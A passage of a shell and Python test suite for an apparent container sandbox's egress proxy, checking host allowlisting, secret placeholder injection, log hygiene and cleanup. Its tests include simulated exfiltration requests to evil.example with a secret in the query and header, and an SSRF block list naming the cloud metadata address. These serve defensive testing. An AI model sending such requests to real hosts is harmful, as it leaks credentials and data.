  compute_egress_spec_canonical '*.npmjs.org API.Anthropic.com github.com' \
    'api.anthropic.com|X-Api-Key|env:SUPER_SECRET_KEY github.com|Authorization|bearer:file:~/.secrets/gh|GH_TOKEN'
")"
CANON_B="$(SUPER_SECRET_KEY="DIFFERENT_SECRET_VALUE" bash -c "
  source '$TMP/zbx_egress_lib.sh'
  compute_egress_spec_canonical 'github.com api.anthropic.com *.npmjs.org' \
    'github.com|authorization|bearer:file:~/.secrets/gh|GH_TOKEN API.Anthropic.com|x-api-key|env:SUPER_SECRET_KEY'
")"
if [[ -n "$CANON_A" && "$CANON_A" == "$CANON_B" ]]; then
  ok "compute_egress_spec_canonical is order- and case-independent"
else
  fail "compute_egress_spec_canonical mismatch: '$CANON_A' vs '$CANON_B'"
fi
assert_not_contains "$CANON_A" "NEVER_LEAK_THIS_VALUE" "compute_egress_spec_canonical never includes secret values"
assert_contains "$CANON_A" "allow_hosts=*.npmjs.org,api.anthropic.com,github.com" "compute_egress_spec_canonical sorts ALLOW_HOSTS"
assert_contains "$CANON_A" "api.anthropic.com|x-api-key|env:SUPER_SECRET_KEY|SUPER_SECRET_KEY" "compute_egress_spec_canonical includes non-secret rule descriptor"

# Test 24: Dry-run topology with ALLOW_HOSTS + SECRET_HEADERS + PORTS
SECRET_FILE="$TMP/test-secret.token"
printf 'top-secret-file-token-999\n' > "$SECRET_FILE"
chmod 600 "$SECRET_FILE"

cat > "$EGRESS_CFG/repos/demo-vp.env" <<EOF
PORTS="5733"
ALLOW_HOSTS="api.anthropic.com *.npmjs.org api.openai.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|env:TEST_ANTHROPIC_KEY api.openai.com|Authorization|bearer:file:$SECRET_FILE|OPENAI_API_KEY"
EOF
OUT_DRY="$(cd "$REPO" && TEST_ANTHROPIC_KEY="sk-ant-real-secret-do-not-leak" ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run)"
assert_contains "$OUT_DRY" "network create --internal --label zbx=true --label zbx.name=demo-vp zbx-net-demo-vp" "creates internal network zbx-net-<name>"
assert_contains "$OUT_DRY" "--name zbx-proxy-demo-vp" "creates proxy sidecar zbx-proxy-<name>"
assert_contains "$OUT_DRY" "--network bridge --memory 256m --cpus 1 --read-only" "locks down proxy sidecar resources and read-only rootfs"
assert_contains "$OUT_DRY" "/run/zbx:rw,nosuid,nodev,noexec," "mounts /run/zbx tmpfs with nosuid,nodev,noexec"
assert_contains "$OUT_DRY" "--label zbx.role=proxy" "labels proxy sidecar with zbx.role=proxy"
assert_contains "$OUT_DRY" "network connect zbx-net-demo-vp zbx-proxy-demo-vp" "connects proxy sidecar to internal network"
assert_contains "$OUT_DRY" "cat > /run/zbx/egress_proxy.py" "delivers proxy script via stdin exec"
assert_contains "$OUT_DRY" "umask 077 && cat > /run/zbx/config.json" "delivers config.json via stdin exec with umask 077"
assert_contains "$OUT_DRY" "exec -d zbx-proxy-demo-vp python3 /run/zbx/egress_proxy.py /run/zbx/config.json" "starts proxy daemon inside sidecar"
assert_contains "$OUT_DRY" "--name zbx-demo-vp --hostname demo-vp --network zbx-net-demo-vp" "attaches workload strictly to internal network"
assert_contains "$OUT_DRY" "-e HTTP_PROXY=http://zbx-proxy-demo-vp:8080" "sets HTTP_PROXY on workload"
assert_contains "$OUT_DRY" "-e HTTPS_PROXY=http://zbx-proxy-demo-vp:8080" "sets HTTPS_PROXY on workload"
assert_contains "$OUT_DRY" "-e http_proxy=http://zbx-proxy-demo-vp:8080" "sets lowercase http_proxy on workload"
assert_contains "$OUT_DRY" "-e https_proxy=http://zbx-proxy-demo-vp:8080" "sets lowercase https_proxy on workload"
assert_contains "$OUT_DRY" "NO_PROXY=localhost,127.0.0.1,::1,zbx-proxy-demo-vp" "sets NO_PROXY including proxy sidecar"
assert_contains "$OUT_DRY" "-e ZBX_SECRET_GATEWAY=http://zbx-proxy-demo-vp:8081" "sets ZBX_SECRET_GATEWAY on workload"
assert_contains "$OUT_DRY" "-e TEST_ANTHROPIC_KEY=zbx-proxy-placeholder" "injects placeholder env var for env: secret"
assert_contains "$OUT_DRY" "-e OPENAI_API_KEY=zbx-proxy-placeholder" "injects placeholder env var for file: secret"
assert_contains "$OUT_DRY" "127.0.0.1:5733:5733" "preserves loopback-only port binding"
assert_not_contains "$OUT_DRY" " -v " "egress topology never emits -v host mount"
assert_not_contains "$OUT_DRY" "--mount" "egress topology never emits --mount"
assert_not_contains "$OUT_DRY" "sk-ant-real-secret-do-not-leak" "dry-run never leaks env secret value"
assert_not_contains "$OUT_DRY" "top-secret-file-token-999" "dry-run never leaks file secret value"

# Test 25: Live stub secret delivery verifies ps/argv safety and exact config.json over stdin
SEC_STUB="$TMP/podman-egress-stub"
cat > "$SEC_STUB" <<'EOF'
#!/usr/bin/env bash
printf 'ARGV: %s\n' "$*" >> "$EGRESS_ARGV_LOG"
case "$1" in
  machine)
    echo "running"
    exit 0
    ;;
  image)
    exit 0
    ;;
  container)
    if [[ "$2" == "exists" ]]; then
      [[ -f "$EGRESS_STATE_DIR/c-$3" ]] && exit 0 || exit 1
    fi
    ;;
  network)
    case "$2" in
      exists)
        [[ -f "$EGRESS_STATE_DIR/n-$3" ]] && exit 0 || exit 1
        ;;
      create)
        net="${@: -1}"
        touch "$EGRESS_STATE_DIR/n-$net"
        exit 0
        ;;
      connect)
        exit 0
        ;;
      rm)
        rm -f "$EGRESS_STATE_DIR/n-$3"
        exit 0
        ;;
    esac
    ;;
  run)
    # Extract --name value
    cname=""
    prev=""
    for a in "$@"; do
      if [[ "$prev" == "--name" ]]; then cname="$a"; break; fi
      prev="$a"
    done
    if [[ "${FAIL_WORKLOAD_RUN:-0}" == "1" && "$cname" == "zbx-demo-vp" ]]; then
      echo "simulated workload run failure" >&2
      exit 125
    fi
    touch "$EGRESS_STATE_DIR/c-$cname"
    touch "$EGRESS_STATE_DIR/r-$cname"
    exit 0
    ;;
  inspect)
    cname="${@: -1}"
    if [[ -f "$EGRESS_STATE_DIR/r-$cname" ]]; then
      echo "true"
    else
      echo "false"
    fi
    exit 0
    ;;
  start)
    touch "$EGRESS_STATE_DIR/r-$2"
    exit 0
    ;;
  rm)
    cname="${@: -1}"
    rm -f "$EGRESS_STATE_DIR/c-$cname" "$EGRESS_STATE_DIR/r-$cname"
    exit 0
    ;;
  exec)
    if [[ "$2" == "-i" && "$*" == *"config.json"* ]]; then
      cat > "$EGRESS_CAPTURED_CONFIG"
      exit 0
    fi
    if [[ "$2" == "-i" && "$*" == *"egress_proxy.py"* ]]; then
      cat > "$EGRESS_CAPTURED_SCRIPT"
      exit 0
    fi
    if [[ "$*" == *"cat /run/zbx/egress.log"* ]]; then
      cat "$EGRESS_LOG_FILE" 2>/dev/null || true
      exit 0
    fi
    if [[ "$*" == *": > /run/zbx/egress.log"* ]]; then
      : > "$EGRESS_LOG_FILE"
      exit 0
    fi
    exit 0
    ;;
  ps)
    exit 0
    ;;
esac
exit 0
EOF
chmod +x "$SEC_STUB"

mkdir -p "$TMP/estate"
: > "$TMP/egress-argv.log"
rm -f "$TMP/captured-config.json" "$TMP/captured-proxy.py"

# Also verify group/world-readable file warning + special chars in env secret
chmod 644 "$SECRET_FILE"
SPECIAL_SECRET='sk-ant-"quoted"\slash$dollar'\''tick'
OUT_LIVE_UP="$(cd "$REPO" && \
  TEST_ANTHROPIC_KEY="$SPECIAL_SECRET" \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-argv.log" \
  EGRESS_CAPTURED_CONFIG="$TMP/captured-config.json" \
  EGRESS_CAPTURED_SCRIPT="$TMP/captured-proxy.py" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" up 2>&1)"
chmod 600 "$SECRET_FILE"

assert_contains "$OUT_LIVE_UP" "group/world-readable" "warns when secret file is group/world-readable"
assert_contains "$OUT_LIVE_UP" "proxy=zbx-proxy-demo-vp" "live up reports proxy sidecar ready"

ARGV_LOG_CONTENT="$(cat "$TMP/egress-argv.log")"
assert_not_contains "$ARGV_LOG_CONTENT" "$SPECIAL_SECRET" "real env secret NEVER appears in engine CLI argv"
assert_not_contains "$ARGV_LOG_CONTENT" "top-secret-file-token-999" "real file secret NEVER appears in engine CLI argv"
assert_contains "$ARGV_LOG_CONTENT" "TEST_ANTHROPIC_KEY=zbx-proxy-placeholder" "workload receives placeholder for env secret"
assert_contains "$ARGV_LOG_CONTENT" "OPENAI_API_KEY=zbx-proxy-placeholder" "workload receives placeholder for file secret"

if [[ -s "$TMP/captured-proxy.py" ]]; then
  ok "proxy script delivered via stdin to sidecar"
else
  fail "proxy script was not delivered to sidecar"
fi

# Verify captured config.json parses cleanly and has exact unmangled secrets
if python3 -c '
import json, sys
cfg = json.load(open(sys.argv[1]))
assert cfg["allow_hosts"] == ["api.anthropic.com", "*.npmjs.org", "api.openai.com"], cfg["allow_hosts"]
assert cfg["secret_headers"]["api.anthropic.com"] == [{"header": "x-api-key", "value": sys.argv[2]}], cfg["secret_headers"]
assert cfg["secret_headers"]["api.openai.com"] == [{"header": "Authorization", "value": "Bearer top-secret-file-token-999"}], cfg["secret_headers"]
assert cfg["placeholder"] == "zbx-proxy-placeholder"
' "$TMP/captured-config.json" "$SPECIAL_SECRET"; then
  ok "config.json delivered over stdin has valid JSON, exact special-char env secret, and Bearer file secret with stripped newline"
else
  fail "captured config.json did not match expected structure/values"
fi

# Missing host env var must fail fast BEFORE creating network or containers
mkdir -p "$TMP/estate-missing"
: > "$TMP/egress-missing-argv.log"
if (cd "$REPO" && \
    unset TEST_ANTHROPIC_KEY; \
    EGRESS_STATE_DIR="$TMP/estate-missing" \
    EGRESS_ARGV_LOG="$TMP/egress-missing-argv.log" \
    ZBX_ENGINE="$SEC_STUB" \
    ZBX_CONFIG_DIR="$EGRESS_CFG" \
    bash "$ZBX" up >/dev/null 2>&1); then
  fail "missing host env var for SECRET_HEADERS should fail"
else
  MLOG="$(cat "$TMP/egress-missing-argv.log")"
  assert_not_contains "$MLOG" "network create" "missing host secret fails fast before creating network"
fi

# Live file:~/... secret expands $HOME on host, injects placeholder env, and strips trailing newline
mkdir -p "$TMP/estate-tilde"
: > "$TMP/egress-tilde-argv.log"
cat > "$EGRESS_CFG/repos/tilde-box.env" <<'EOF'
ALLOW_HOSTS="api.anthropic.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|file:~/.secrets/api.tok"
EOF
(cd "$REPO" && \
  HOME="$TMP/tilde-sec-home" \
  EGRESS_STATE_DIR="$TMP/estate-tilde" \
  EGRESS_ARGV_LOG="$TMP/egress-tilde-argv.log" \
  EGRESS_CAPTURED_CONFIG="$TMP/captured-tilde-config.json" \
  EGRESS_CAPTURED_SCRIPT="$TMP/captured-tilde-proxy.py" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" up --name tilde-box >/dev/null)
TILDE_ARGV="$(cat "$TMP/egress-tilde-argv.log")"
assert_not_contains "$TILDE_ARGV" "tilde-secret-value" "live file:~/... secret never appears in engine CLI argv"
assert_contains "$TILDE_ARGV" "ZBX_SECRET_X_API_KEY=zbx-proxy-placeholder" "live file:~/... passes default placeholder env to workload"
if python3 -c '
import json, sys
cfg = json.load(open(sys.argv[1]))
assert cfg["secret_headers"]["api.anthropic.com"] == [{"header": "x-api-key", "value": "tilde-secret-value"}], cfg
' "$TMP/captured-tilde-config.json"; then
  ok "live file:~/... expands host HOME and delivers trimmed secret in config.json"
else
  fail "live file:~/... produced wrong config.json"
fi

# Test 26: Existing stopped container reuse starts proxy sidecar before workload
rm -f "$TMP/estate/r-zbx-demo-vp" "$TMP/estate/r-zbx-proxy-demo-vp"
: > "$TMP/egress-reuse.log"
(cd "$REPO" && \
  TEST_ANTHROPIC_KEY="reused-secret" \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-reuse.log" \
  EGRESS_CAPTURED_CONFIG="$TMP/captured-config-reuse.json" \
  EGRESS_CAPTURED_SCRIPT="$TMP/captured-proxy-reuse.py" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" up >/dev/null)
REUSE_LOG="$(cat "$TMP/egress-reuse.log")"
assert_contains "$REUSE_LOG" "ARGV: start zbx-proxy-demo-vp" "restarts stopped proxy sidecar on container reuse"
assert_contains "$REUSE_LOG" "ARGV: start zbx-demo-vp" "restarts stopped workload container on reuse"
PROXY_LINE="$(grep -n "ARGV: start zbx-proxy-demo-vp" "$TMP/egress-reuse.log" | head -n1 | cut -d: -f1)"
WORK_LINE="$(grep -n "ARGV: start zbx-demo-vp" "$TMP/egress-reuse.log" | head -n1 | cut -d: -f1)"
if [[ -n "$PROXY_LINE" && -n "$WORK_LINE" && "$PROXY_LINE" -lt "$WORK_LINE" ]]; then
  ok "proxy sidecar is started before workload container on reuse"
else
  fail "proxy sidecar was not started before workload container"
fi

# Test 27: zbx egress reads blocked-host log, formats summary + approval hint, supports --all, --tail, --clear
cat > "$TMP/fake-egress.log" <<'EOF'
{"ts":"2026-12-31T18:00:01Z","action":"allowed","listener":"proxy","method":"CONNECT","host":"api.anthropic.com","port":443,"reason":"allowed"}
{"ts":"2026-12-31T18:00:02Z","action":"blocked","listener":"proxy","method":"CONNECT","host":"evil.example","port":443,"reason":"host not in ALLOW_HOSTS"}
{"ts":"2026-12-31T18:00:03Z","action":"blocked","listener":"proxy","method":"GET","host":"telemetry.vendor.io","port":80,"reason":"host not in ALLOW_HOSTS"}
{"ts":"2026-12-31T18:00:04Z","action":"blocked","listener":"proxy","method":"CONNECT","host":"evil.example","port":443,"reason":"host not in ALLOW_HOSTS"}
EOF

OUT_EGRESS="$(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress)"
assert_contains "$OUT_EGRESS" "evil.example:443" "zbx egress displays blocked host:port"
assert_contains "$OUT_EGRESS" "telemetry.vendor.io:80" "zbx egress displays blocked HTTP host:port"
assert_contains "$OUT_EGRESS" "Blocked hosts (unique):" "zbx egress shows unique blocked host summary"
assert_contains "$OUT_EGRESS" "ALLOW_HOSTS=" "zbx egress shows approval hint for ALLOW_HOSTS"
assert_not_contains "$OUT_EGRESS" "api.anthropic.com:443" "zbx egress defaults to blocked-only events"

OUT_EGRESS_ALL="$(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress --all)"
assert_contains "$OUT_EGRESS_ALL" "api.anthropic.com:443" "zbx egress --all includes allowed events"

OUT_EGRESS_TAIL="$(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress --tail 1)"
assert_contains "$OUT_EGRESS_TAIL" "2026-12-31T18:00:04Z" "zbx egress --tail 1 shows newest matching event"
assert_not_contains "$OUT_EGRESS_TAIL" "2026-12-31T18:00:02Z" "zbx egress --tail 1 omits older events"

(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-cmd.log" \
  EGRESS_LOG_FILE="$TMP/fake-egress.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" egress --clear >/dev/null)
if [[ ! -s "$TMP/fake-egress.log" ]]; then
  ok "zbx egress --clear truncates egress log"
else
  fail "zbx egress --clear did not truncate egress log"
fi

# zbx egress fails clearly on Tart and when no proxy sidecar exists
if OUT_EGRESS_TART="$(cd "$REPO" && ZBX_ENGINE=tart ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" egress 2>&1)"; then
  fail "zbx egress should fail on Tart"
else
  assert_contains "$OUT_EGRESS_TART" "tart engine does not support ALLOW_HOSTS" "zbx egress fails clearly on Tart"
fi

if OUT_EGRESS_NOPROXY="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" egress 2>&1)"; then
  fail "zbx egress should fail when no proxy sidecar exists"
else
  assert_contains "$OUT_EGRESS_NOPROXY" "no egress proxy sidecar found" "zbx egress reports missing proxy sidecar"
fi

# Test 28: zbx down removes workload, proxy sidecar, and internal network (live + dry-run)
OUT_DOWN_DRY="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" down --dry-run)"
assert_contains "$OUT_DOWN_DRY" "rm -f zbx-demo-vp" "down --dry-run removes workload container"
assert_contains "$OUT_DOWN_DRY" "rm -f zbx-proxy-demo-vp" "down --dry-run removes proxy sidecar"
assert_contains "$OUT_DOWN_DRY" "network rm zbx-net-demo-vp" "down --dry-run removes internal network"

: > "$TMP/egress-down.log"
(cd "$REPO" && \
  EGRESS_STATE_DIR="$TMP/estate" \
  EGRESS_ARGV_LOG="$TMP/egress-down.log" \
  ZBX_ENGINE="$SEC_STUB" \
  ZBX_CONFIG_DIR="$EGRESS_CFG" \
  bash "$ZBX" down >/dev/null)
DOWN_LOG="$(cat "$TMP/egress-down.log")"
assert_contains "$DOWN_LOG" "ARGV: rm -f zbx-demo-vp" "live down removes workload container"
assert_contains "$DOWN_LOG" "ARGV: rm -f zbx-proxy-demo-vp" "live down removes proxy sidecar"
assert_contains "$DOWN_LOG" "ARGV: network rm zbx-net-demo-vp" "live down removes internal network"
if [[ ! -e "$TMP/estate/c-zbx-demo-vp" && ! -e "$TMP/estate/c-zbx-proxy-demo-vp" && ! -e "$TMP/estate/n-zbx-net-demo-vp" ]]; then
  ok "live down cleans all state files (workload, proxy, network)"
else
  fail "live down left behind state"
fi

# Test 29: Rollback cleans up proxy sidecar and internal network if workload run fails
mkdir -p "$TMP/estate-rb"
: > "$TMP/egress-rb.log"
if (cd "$REPO" && \
    FAIL_WORKLOAD_RUN=1 \
    TEST_ANTHROPIC_KEY="rollback-secret" \
    EGRESS_STATE_DIR="$TMP/estate-rb" \
    EGRESS_ARGV_LOG="$TMP/egress-rb.log" \
    EGRESS_CAPTURED_CONFIG="$TMP/captured-rb-config.json" \
    EGRESS_CAPTURED_SCRIPT="$TMP/captured-rb-proxy.py" \
    ZBX_ENGINE="$SEC_STUB" \
    ZBX_CONFIG_DIR="$EGRESS_CFG" \
    bash "$ZBX" up >/dev/null 2>&1); then
  fail "failed workload run with egress should exit non-zero"
else
  RB_LOG="$(cat "$TMP/egress-rb.log")"
  assert_contains "$RB_LOG" "ARGV: rm -f zbx-proxy-demo-vp" "rollback removes proxy sidecar on workload run failure"
  assert_contains "$RB_LOG" "ARGV: network rm zbx-net-demo-vp" "rollback removes internal network on workload run failure"
  if [[ ! -e "$TMP/estate-rb/c-zbx-proxy-demo-vp" && ! -e "$TMP/estate-rb/n-zbx-net-demo-vp" ]]; then
    ok "rollback leaves zero leaked proxy sidecars or networks"
  else
    fail "rollback leaked proxy sidecar or network"
  fi
fi

# Test 30: Python unit & live integration tests directly exercising images/zbx-egress-proxy.py
if command -v python3 >/dev/null 2>&1; then
  if python3 - "$ROOT/images/zbx-egress-proxy.py" "$TMP" <<'PYEOF'
import http.client
import http.server
import importlib.util
import json
import os
import socket
import stat
import subprocess
import sys
import tempfile
import threading
import time

proxy_path = sys.argv[1]
tmp_root = sys.argv[2]

spec = importlib.util.spec_from_file_location("zbx_egress_proxy", proxy_path)
assert spec and spec.loader
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

# 1. Host matcher: exact and wildcard matching + normalization
allow = mod.HostAllowlist(["github.com", "*.github.com", "*.npmjs.org"])
assert allow.matches("github.com")
assert allow.matches("GITHUB.COM")
assert allow.matches("github.com.")
assert not allow.matches("github.com..")
assert not allow.matches("evilgithub.com")
assert not allow.matches("github.com:443")
assert not allow.matches("user@github.com")
assert allow.matches("api.github.com")
assert allow.matches("a.b.github.com")
assert allow.matches("registry.npmjs.org")
assert not allow.matches("npmjs.org")
assert not allow.matches("evilnpmjs.org")

exact_only = mod.HostAllowlist(["github.com"])
assert exact_only.matches("github.com")
assert not exact_only.matches("api.github.com")
assert not exact_only.matches("evilgithub.com")

# Reject invalid patterns
for bad in ["*", "*.*", "*.", "*.com", "https://github.com", "github.com/a", "evil;host"]:
    try:
        mod.HostAllowlist([bad])
        raise AssertionError(f"should reject {bad}")
    except ValueError:
        pass

# 2. SSRF IP blocking
for blocked_ip in [
    "127.0.0.1",
    "127.0.1.1",
    "::1",
    "169.254.169.254",
    "169.254.0.1",
    "fe80::1",
    "fd00:ec2::254",
    "0.0.0.0",
    "::",
    "::ffff:127.0.0.1",
    "::ffff:169.254.169.254",
]:
    assert mod.is_blocked_ip(blocked_ip, allow_loopback=False), f"must block {blocked_ip}"

assert not mod.is_blocked_ip("127.0.0.1", allow_loopback=True)
assert mod.is_blocked_ip("169.254.169.254", allow_loopback=True)  # metadata STILL blocked even in test loopback mode!
assert not mod.is_blocked_ip("93.184.216.34", allow_loopback=False)

# 3. Config file immediate unlink (both valid and invalid config)
work = tempfile.mkdtemp(dir=tmp_root)
bad_cfg_path = os.path.join(work, "bad-config.json")
with open(bad_cfg_path, "w") as f:
    json.dump({"allow_hosts": ["*.com"]}, f)
try:
    mod.load_and_unlink_config(bad_cfg_path)
    raise AssertionError("invalid config should raise")
except ValueError:
    pass
assert not os.path.exists(bad_cfg_path), "invalid config file must still be unlinked immediately"

# 4. Spin up a local echo upstream HTTP server
received_requests = []

class EchoUpstreamHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, fmt, *args):
        return
    def _handle(self):
        cl = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(cl).decode("utf-8") if cl > 0 else ""
        if self.path == "/stream":
            self.send_response(200)
            self.send_header("Content-Type", "text/event-stream")
            self.send_header("Transfer-Encoding", "chunked")
            self.send_header("Connection", "close")
            self.end_headers()
            for part in (b"data: one\n\n", b"data: two\n\n"):
                self.wfile.write(f"{len(part):x}\r\n".encode("ascii") + part + b"\r\n")
                self.wfile.flush()
            self.wfile.write(b"0\r\n\r\n")
            self.wfile.flush()
            return
        rec = {
            "method": self.command,
            "path": self.path,
            "headers": {k.lower(): v for k, v in self.headers.items()},
            "body": body,
        }
        received_requests.append(rec)
        payload = json.dumps(rec).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(payload)
    do_GET = _handle
    do_POST = _handle

upstream = http.server.ThreadingHTTPServer(("127.0.0.1", 0), EchoUpstreamHandler)
upstream_port = upstream.server_address[1]
upstream_thread = threading.Thread(target=upstream.serve_forever, kwargs={"poll_interval": 0.1}, daemon=True)
upstream_thread.start()

log_path = os.path.join(work, "egress.log")
cfg_path = os.path.join(work, "config.json")
REAL_KEY = "sk-ant-unit-test-secret-xyz"
REAL_BEARER = "Bearer tok-unit-test-secret-789"
with open(cfg_path, "w") as f:
    json.dump(
        {
            "allow_hosts": ["localhost", "api.example.test", "allowed-only.test"],
            "secret_headers": {
                "localhost": [{"header": "x-api-key", "value": REAL_KEY}],
                "api.example.test": [
                    {"header": "x-api-key", "value": REAL_KEY},
                    {"header": "Authorization", "value": REAL_BEARER},
                ],
            },
            "placeholder": "zbx-proxy-placeholder",
            "log_path": log_path,
            "listen_host": "127.0.0.1",
            "proxy_port": 0,
            "gateway_port": 0,
            "allowed_connect_ports": [80, 443, upstream_port],
            "test_upstream_overrides": {
                "api.example.test": {"host": "127.0.0.1", "port": upstream_port, "scheme": "http"},
            },
        },
        f,
    )

cfg = mod.load_and_unlink_config(
    cfg_path,
    allow_loopback_upstream=True,
    insecure_test_upstream_http=True,
)
assert not os.path.exists(cfg_path), "valid config file must be unlinked immediately on startup"

srv = mod.EgressProxyServer(cfg)
proxy_port = srv.proxy_server.server_address[1]
gateway_port = srv.gateway_server.server_address[1]
srv.start_background()

try:
    # Verify egress.log created with mode 0644
    log_mode = stat.S_IMODE(os.stat(log_path).st_mode)
    assert log_mode == 0o644, f"expected 0644 log mode, got {oct(log_mode)}"

    # 4a. Listener 1 (:8080) — blocked plain HTTP returns 403 and logs without leaking headers/query
    c = http.client.HTTPConnection("127.0.0.1", proxy_port, timeout=5)
    c.request(
        "GET",
        "http://evil.example/exfil?secret=query-secret-never-log",
        headers={"Host": "evil.example", "Authorization": "Bearer hdr-secret-never-log"},
    )
    r = c.getresponse()
    body = r.read().decode("utf-8")
    c.close()
    assert r.status == 403, f"expected 403, got {r.status}"
    assert "evil.example" in body

    # 4b. Listener 1 (:8080) — blocked CONNECT returns 403
    s = socket.create_connection(("127.0.0.1", proxy_port), timeout=5)
    s.sendall(b"CONNECT blocked-tls.example:443 HTTP/1.1\r\nHost: blocked-tls.example:443\r\n\r\n")
    resp_bytes = s.recv(4096)
    s.close()
    assert b"403 Forbidden" in resp_bytes, resp_bytes

    # 4c. Listener 1 (:8080) — disallowed port on allowed host returns 403
    s = socket.create_connection(("127.0.0.1", proxy_port), timeout=5)
    s.sendall(b"CONNECT localhost:9999 HTTP/1.1\r\nHost: localhost:9999\r\n\r\n")
    resp_bytes = s.recv(4096)
    s.close()
    assert b"403 Forbidden" in resp_bytes, resp_bytes

    # 4d. Listener 1 (:8080) — allowlisted plain HTTP succeeds AND NEVER injects SECRET_HEADERS over cleartext!
    c = http.client.HTTPConnection("127.0.0.1", proxy_port, timeout=5)
    c.request(
        "GET",
        f"http://localhost:{upstream_port}/cleartext-check",
        headers={"Host": f"localhost:{upstream_port}", "x-api-key": "zbx-proxy-placeholder"},
    )
    r = c.getresponse()
    data = json.loads(r.read().decode("utf-8"))
    c.close()
    assert r.status == 200
    assert data["path"] == "/cleartext-check"
    assert data["headers"].get("x-api-key") == "zbx-proxy-placeholder", "Listener 1 must NEVER inject real secrets over cleartext HTTP"
    assert data["headers"].get("x-api-key") != REAL_KEY

    # 4e. Listener 1 (:8080) — allowlisted CONNECT tunnels bytes blindly end-to-end
    s = socket.create_connection(("127.0.0.1", proxy_port), timeout=5)
    s.sendall(f"CONNECT localhost:{upstream_port} HTTP/1.1\r\nHost: localhost:{upstream_port}\r\n\r\n".encode())
    connect_resp = b""
    while b"\r\n\r\n" not in connect_resp:
        chunk = s.recv(4096)
        assert chunk
        connect_resp += chunk
    assert b"200 Connection Established" in connect_resp, connect_resp
    s.sendall(f"GET /tunneled HTTP/1.1\r\nHost: localhost:{upstream_port}\r\nConnection: close\r\n\r\n".encode())
    tunneled_resp = b""
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        tunneled_resp += chunk
    s.close()
    assert b'"/tunneled"' in tunneled_resp, tunneled_resp

    # 4f. Listener 2 (:8081) — injects real secrets and strips placeholder & forged case-variant headers
    c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
    c.request(
        "POST",
        "/api.example.test/v1/messages?beta=1",
        body=b'{"hello":"world"}',
        headers={
            "Host": f"127.0.0.1:{gateway_port}",
            "Content-Type": "application/json",
            "X-API-KEY": "zbx-proxy-placeholder",
            "authorization": "Bearer forged-client-token",
            "X-Custom": "keep-me",
        },
    )
    r = c.getresponse()
    data = json.loads(r.read().decode("utf-8"))
    c.close()
    assert r.status == 200, f"expected 200, got {r.status}"
    assert data["method"] == "POST"
    assert data["path"] == "/v1/messages?beta=1"
    assert data["body"] == '{"hello":"world"}'
    assert data["headers"]["host"] == "api.example.test"
    assert data["headers"]["x-api-key"] == REAL_KEY
    assert data["headers"]["authorization"] == REAL_BEARER
    assert data["headers"]["x-custom"] == "keep-me"

    # 4f-2. Listener 2 (:8081) — relays chunked streaming responses cleanly
    c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
    c.request("GET", "/api.example.test/stream")
    r = c.getresponse()
    stream_body = r.read().decode("utf-8")
    c.close()
    assert r.status == 200
    assert stream_body == "data: one\n\ndata: two\n\n", repr(stream_body)

    # 4g. Listener 2 (:8081) — rejects allowlisted host that has NO SECRET_HEADERS rule
    c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
    c.request("GET", "/allowed-only.test/ping")
    r = c.getresponse()
    r.read()
    c.close()
    assert r.status == 403, f"expected 403 for non-secret host on gateway, got {r.status}"

    # 4h. Listener 2 (:8081) — rejects non-allowlisted host and malformed host
    for bad_gw_path in ["/evil.example/steal", "//evil.example/steal", "/api.example.test:8443/x", "/user@api.example.test/x", "/"]:
        c = http.client.HTTPConnection("127.0.0.1", gateway_port, timeout=5)
        c.request("GET", bad_gw_path)
        r = c.getresponse()
        r.read()
        c.close()
        assert r.status == 403, f"expected 403 for gateway path {bad_gw_path}, got {r.status}"

    # 4i. Verify structured egress.log contents & zero secret leakage
    with open(log_path, "r", encoding="utf-8") as fh:
        raw_log = fh.read()
    assert REAL_KEY not in raw_log, "REAL_KEY leaked into egress.log!"
    assert REAL_BEARER not in raw_log, "REAL_BEARER leaked into egress.log!"
